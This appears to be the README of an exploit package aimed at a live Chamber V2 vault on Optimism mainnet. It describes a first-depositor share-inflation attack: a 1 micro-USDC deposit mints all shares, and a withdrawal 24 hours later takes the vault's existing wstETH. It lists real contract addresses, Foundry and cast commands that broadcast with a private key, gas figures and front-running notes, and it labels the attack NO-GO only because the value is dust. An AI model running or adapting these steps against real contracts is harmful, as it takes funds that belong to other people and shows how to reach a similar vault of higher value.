# EX-07 — Chamber Vaults DNY5 (Optimism) guarded broadcast package

**Verdict: NO-GO (category `no_go`)** — this package is complete and guarded for audit/reproduction, but the
extraction is **$0.004357 gross in-kind** and **negative all-in from the Ethereum treasury**. Do not broadcast
unless you have read the report and accept a dust experiment; the default mode is dry-run only.

## What this does

Two ordinary permissionless transactions against a public zero-supply Chamber V2 vault:

1. `ACTION=deposit` — `USDC.approve(VAULT,1)` + `VAULT.deposit(USDC,1)` (1 micro-USDC).
   The vault mints `depositValue` shares (≈999,761,270,000 at pinned block 161150088) while
   ignoring the pre-existing `totalFundValue()` (≈$0.004357). You become 100% shareholder.
2. Wait the vault's `getExitCooldown() = 86400` seconds (24 h).
3. `ACTION=withdraw` — `VAULT.withdraw(balanceOf(sender))`. Aave guard withdraws the vault's
   `aWstETH` (2,345,314,714,706 wei = 2.345314714706e-6 wstETH) to you and returns the
   1 micro-USDC principal.

No role, no admin key, no victim action, no flashloan. The first deposit permanently sets
`totalSupply > 0`, so this is **one-shot per vault**, not loopable.

## Addresses (Optimism mainnet, chain id 10)

| Role | Address |
|---|---|
| Vault proxy (DNY5) | `0xA5d8b370578f9E9EEb9Cf7B7fad6cd5Ab7D99a64` |
| PoolManagerLogic | `0x1107d9c38f053bD3d4246b06A33Afca012216231` |
| PoolLogic implementation | `0x692e5fb516d24724884ca1719bcc379bb5c51b66` |
| Factory | `0x5e61a079A178f0E5784107a4963baAe0c5a680c6` |
| USDC (6 decimals, deposit asset) | `0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85` |
| wstETH | `0x1F32b1c2345538c0c6f582fCB022739c4A194Ebb` |
| aWstETH (Aave v3 receipt) | `0xc45a479877e1e9dfe9fcd4056c699575a1045daa` |
| Aave v3 Pool | `0x794a61358D6845594F94dc1DB02A252b5b4814aD` |
| Uniswap V3 wstETH/WETH fee=100 | `0x04F6C85A1B00F6D9B75f91FD23835974Cc07E65c` |

Explorer: https://optimistic.etherscan.io/address/0xA5d8b370578f9E9EEb9Cf7B7fad6cd5Ab7D99a64

## Environment variables (names only — never put values in files)

| Name | Required | Meaning |
|---|---|---|
| `RPC_URL` | yes | Optimism mainnet RPC (chain id 10). Public fallback: `https://mainnet.optimism.io` |
| `PRIVATE_KEY` | yes | Broadcaster private key (env only; never echoed by these scripts) |
| `ACTION` | no (default `deposit`) | `deposit` or `withdraw` |
| `DEPOSIT_UNITS` | no (default `1`) | micro-USDC units to deposit (1 = 0.000001 USDC) |
| `CONFIRM_BROADCAST` | broadcast only | Must be exactly `YES` with `--broadcast` |

No key-bearing RPC URL is embedded in this package. Keep `.env` local and gitignored.

## Preflight + dry-run (default; no transactions)

```bash
cd broadcast
export RPC_URL="https://mainnet.optimism.io"
# export PRIVATE_KEY=...   # set in your local env only; never on the command line or in files
ACTION=deposit ./run.sh
```

This runs `cast` preflight reads and `forge script ... --fork-url "$RPC_URL"` **without `--broadcast`**.
Expected preflight at pinned block 161150088 (or newer while state unchanged):

```
PREFLIGHT chain=10 block=161150088 action=deposit sender=<your address>
PREFLIGHT vault=0xA5d8... supply=0 totalFundValue=4357263049169950 private=false cooldown=86400
PREFLIGHT senderUSDC=<>=1> required=1
```

Expected dry-run result: approve + deposit simulated, shares minted ≈ `999761270000` (depends on
live USDC aggregator answer; if `totalFundValue` or USDC price moved slightly the minted amount changes).
`forge script` simulation needs the sender EOA to actually hold ≥1 micro-USDC on Optimism and a tiny
amount of ETH for gas. If you only want a read-only preflight without a funded key, run the `cast` calls
shown in `../REPORT.md` §9.

## Broadcast (guarded; NO-GO — not recommended)

Both the `--broadcast` flag **and** `CONFIRM_BROADCAST=YES` are required; chain id must be 10.

```bash
cd broadcast
export RPC_URL="https://mainnet.optimism.io"
export PRIVATE_KEY=...               # env only
CONFIRM_BROADCAST=YES ACTION=deposit ./run.sh --broadcast
# wait >86400s (safe: 86401s / next block after cooldown)
CONFIRM_BROADCAST=YES ACTION=withdraw ./run.sh --broadcast
```

Alternatively, `ACTION=deposit ./submit.sh` / `ACTION=withdraw ./submit.sh` are also dry-run by default
and require `CONFIRM_BROADCAST=YES` + `--broadcast` to send via `cast send`.

Expected output/tx behavior:
- Deposit tx: `approve` then `deposit`; share balance equals minted shares.
- Withdraw tx: only after `getExitRemainingCooldown(sender) == 0` (24 h); receives
  `2,345,314,714,706` wei wstETH (~$0.004357 at $1,857.86/wstETH) plus exactly 1 micro-USDC back.
- Gas measured on fork: deposit 682,905; withdraw 943,551; ~1.74M total gas for 3 txs
  ≈ `$0.00260` at OP gas price 1,003,807 wei and ETH $1,486.82, plus ~`8.99e8` wei L1 data fee/tx.

## Abort conditions (script enforces)

- `RPC_URL` chain id ≠ 10.
- `ACTION=deposit` and `totalSupply() != 0` (someone already captured it / state changed) or
  `privatePool() == true` or `getExitCooldown() != 86400` or `totalFundValue() == 0`
  or sender USDC balance < `DEPOSIT_UNITS`.
- `ACTION=withdraw` and sender share balance == 0 or `getExitRemainingCooldown(sender) != 0`.
- Missing `PRIVATE_KEY`/`RPC_URL`, or `--broadcast` without `CONFIRM_BROADCAST=YES`.
- Manually abort if `totalFundValue()` is no longer ~$0.004 (e.g., Aave reserve frozen/withdraw reverts)
  or if OP L2 gas price / L1 base fee makes net ≤ 0; at live pin net in-kind is only ~$0.00176.

## Private mempool / front-running

Optimism mainnet has **no public P2P mempool** like Ethereum; transactions are submitted to the OP
sequencer via the RPC endpoint (`RPC_URL`). There is no Flashbots Protect/MEV Blocker equivalent for
Optimism OP Stack orderflow. Mitigation: submit directly to the sequencer, keep the value dust
($0.004 gross / ~$0.0018 net), and accept that a copycat who sees the pending first deposit could
front-run it; at this value no rational searcher will spend gas to steal it. Do not send to a
third-party public mempool.

## Reproduce the full 24 h path on a local fork (no keys, no broadcast)

```bash
cd broadcast
forge test --match-path test/ForkProof.t.sol -vv
```

This forks Optimism block 161150088, sources 1 micro-USDC from the aUSDC holder in the test only,
executes deposit/warp/withdraw, asserts wstETH gained == `2345314714706` wei, and includes two negative
controls (zero-share withdraw reverts; withdraw 1 s before 86400 s reverts). It does **not** touch mainnet.

## Files

- `run.sh` — guarded Foundry-script runner (preflight, default dry-run, broadcast gate, chain-id check).
- `submit.sh` — guarded `cast send` alternative (same gates).
- `script/Exploit.s.sol` — Foundry script using `vm.startBroadcast(pk)`, reading `PRIVATE_KEY`/`RPC_URL`/`ACTION`.
- `test/ForkProof.t.sol` — fork proof + negative controls.
- `unsigned_txs.json` — unsigned calldata templates for approve/deposit/withdraw (no keys).
- `foundry.toml` — solc 0.8.24 build config; no vendored dependencies.
